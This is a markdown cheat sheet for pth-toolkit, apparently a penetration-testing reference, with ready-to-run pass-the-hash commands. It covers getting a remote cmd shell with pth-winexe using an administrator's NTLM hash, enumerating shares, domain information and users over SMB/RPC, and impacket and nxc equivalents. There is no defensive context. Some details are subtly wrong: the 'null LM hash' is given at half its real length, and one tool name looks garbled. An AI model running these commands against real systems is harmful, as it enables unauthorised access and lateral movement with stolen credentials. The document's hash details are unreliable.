# Introduction
+ Passing-the-hash (pth-toolkit) patches standard Samba / Windows tools so they accept NTLM hashes directly instead of passwords.
+ Ships `pth-*` clones of winexe, psexefull, rpcclient, smbclient, net, and more — no need to rewrite every tool to support hashes.
+ Golden oldie from the "passing-the-hash" research; mostly superseded by impacket / CrackMapExec `-H` pass-the-hash flags.

# Commands
1. **Get an interactive shell on a remote Windows host with only the NTLM hash:**
```bash
$ pth-winexe -U 'CORP/administrator%aad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0' //192.168.1.10 cmd
```
+ (empty LM hash + NT hash is the normal form — `%` separates user from hash).

2. **List the shares the hash grants access to:**
```bash
$ pth-smbclient -L //192.168.1.10 -U 'admin%<LM>:<NT>'
```

3. **Enumerate the remote SAM database / RPC with the hash:**
```bash
$ pth-rpcclient //192.168.1.10 -U 'admin%<LM>:<NT>' -c 'querydominfo'
```

4. **pth-net — admin-style tasks on the remote box:**
```bash
$ pth-net rpc -I 192.168.1.10 -U 'admin%<hash>' user list
```

5. **Impacket-style pass-the-hash (modern alternative, same credential):**
```bash
$ impacket-psexec -hashes ':31d6cfe0d16ae931b73c59d7e0c089c0' corp/admin@192.168.1.10
```
+ see impacket-scripts.md — most modern tools accept `-H <hash>` natively now.

## Options
+ *-U*          : credentials string `user%password` or `user%LM:NT`.
+ *--pw-nt-hash* : (some pth tools) treat the password field as an NT hash.
+ *-I*          : target IP for pth-net.
+ *//IP/SHARE*  : UNC-style SMB target.

## Notes
+ On Kali: the tools ship inside the `passing-the-hash` / `pth-toolkit` package — `apt install passing-the-hash` (check `apt-cache search pth-`).
+ On Arch: not packaged — build the patched samba from github.com/byt3bl33d3r/pth-toolkit or the original by Core Security; install via AUR if a package exists.
+ Format is always `LM:NT`; use the null LM `aad3b435b51404ee` when only the NT hash is known.
+ Modern equivalents: `nxc smb <ip> -u user -H <hash>` or impacket `-hashes`.
+ Only works where the SMB/RPC server accepts NTLM — Kerberos-only setups (`nxc ... -k`) bypass it.
